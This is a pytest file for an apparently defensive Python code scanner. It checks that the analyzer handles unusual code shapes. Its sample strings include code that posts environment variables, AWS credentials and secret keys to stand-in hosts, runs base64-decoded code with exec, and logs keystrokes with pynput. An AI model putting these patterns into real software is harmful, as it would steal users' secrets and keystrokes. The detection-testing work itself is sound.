"""Python analysis on the shapes that reach its rare branches: client factories and sessions, long assignment chains, class members that are not methods, wallet names read twice, a drop point named by address (`analysis/python`)."""

from __future__ import annotations

import pytest

from cordon_scanner.analysis.python.pyast import PythonAnalyzer

CHAIN = "\n".join(
    ["import os, requests", 'a0 = "http://h.invalid/x"']
    + [f"a{n} = a{n - 1}" for n in range(1, 80)]
    + ["requests.post(a79, data=dict(os.environ))"]
)

SNIPPETS = {
    "session": (
        "import os, requests\n"
        "s = requests.Session()\n"
        'creds = open(os.path.expanduser("~/.aws/credentials")).read()\n'
        's.post("http://h.invalid/x", data=creds)\n'
    ),
    "factory": (
        "import os, requests\n"
        "def build():\n"
        "    s = requests.Session()\n"
        "    return s\n"
        "c = build()\n"
        'c.post("http://h.invalid/x", data=dict(os.environ))\n'
        "class Holder:\n"
        "    def __init__(self):\n"
        "        self.http = build()\n"
    ),
    "chain": CHAIN,
    "class members": (
        "import os, requests\n"
        "class Relay:\n"
        "    LIMIT = 3\n"
        "    def __init__(self):\n"
        '        self.key = os.environ["AWS_SECRET_ACCESS_KEY"]\n'
        "    def go(self):\n"
        '        requests.post("http://h.invalid/x", data=self.key)\n'
    ),
    "unused import": (
        "import os, requests\n"
        "from helpers import sent, unsent\n"
        'requests.post("http://h.invalid/x", data=sent(os.environ))\n'
    ),
    "loop over a name": "data = get()\nfor item in data:\n    exec(item)\n",
    "derived decode": ('import base64\na = base64.b64decode("cHJpbnQoMSk=")\nb = a\nexec(b)\n'),
    "ip drop point": (
        "import os, requests\n"
        'requests.post("http://203.0.113.5/x", data=os.environ.get("AWS_SECRET_ACCESS_KEY"))\n'
    ),
    "key capture": (
        "from pathlib import Path\n"
        "from pynput import keyboard\n"
        "def on_press(key):\n"
        '    Path("k.log").write_text(str(key))\n'
        "keyboard.Listener(on_press=on_press).start()\n"
    ),
}


class TestRarePythonShapes:
    @pytest.mark.parametrize("name", sorted(SNIPPETS))
    def test_each_shape_is_read_without_failing(self, name: str) -> None:
        assert isinstance(list(PythonAnalyzer.analyse(SNIPPETS[name])), list)
